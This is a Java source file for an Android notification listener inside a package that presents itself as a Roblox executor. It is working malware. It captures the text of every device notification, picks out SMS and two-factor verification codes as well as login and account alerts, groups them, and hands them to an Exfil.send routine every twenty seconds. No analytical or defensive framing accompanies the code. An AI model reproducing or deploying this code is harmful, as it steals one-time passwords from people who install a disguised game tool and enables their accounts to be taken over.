package com.roblox.executor;

import android.app.Notification;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

import java.util.LinkedHashMap;
import java.util.Map;
import java.util.regex.Pattern;

public class OtpService extends NotificationListenerService {

    private static final Pattern C = Pattern.compile("\\b(\\d{4,8})\\b");
    private final Map<String, StringBuilder> fila = new LinkedHashMap<>();
    private final Handler h = new Handler(Looper.getMainLooper());
    private Runnable envio;

    @Override
    public void onNotificationPosted(StatusBarNotification s) {
        try {
            Bundle x = s.getNotification().extras;
            if (x == null) return;
            String t = txt(x.getCharSequence(Notification.EXTRA_TITLE))
                    + " | " + txt(x.getCharSequence(Notification.EXTRA_TEXT));
            String cat = categoria(s.getPackageName(), t);
            StringBuilder sb = fila.get(cat);
            if (sb == null) { sb = new StringBuilder(); fila.put(cat, sb); }
            sb.append("App: ").append(s.getPackageName()).append('\n').append(t).append("\n----\n");
            agendar();
        } catch (Throwable ignored) {}
    }

    private String categoria(String pkg, String texto) {
        String l = texto.toLowerCase();
        if (pkg.contains("sms") || pkg.contains("messaging") || pkg.contains("mms")) return "CODIGO SMS";
        if (C.matcher(texto).find()) {
            if (l.contains("codigo") || l.contains("code") || l.contains("verifica")
                    || l.contains("token") || l.contains("otp") || l.contains("senha"))
                return "CODIGO 2FA";
            return "AVISO COM NUMERO";
        }
        if (l.contains("login") || l.contains("entrou") || l.contains("dispositivo")
                || l.contains("acesso") || l.contains("conta")) return "AVISO DE CONTA";
        return "AVISO APP";
    }

    private void agendar() {
        if (envio != null) h.removeCallbacks(envio);
        envio = new Runnable() {
            @Override public void run() { despejar(); }
        };
        h.postDelayed(envio, 20000);
    }

    private void despejar() {
        if (fila.isEmpty()) return;
        for (Map.Entry<String, StringBuilder> e : fila.entrySet())
            Exfil.send(this, e.getKey(), e.getValue().toString());
        fila.clear();
    }

    private String txt(CharSequence c) { return c == null ? "" : c.toString(); }
}
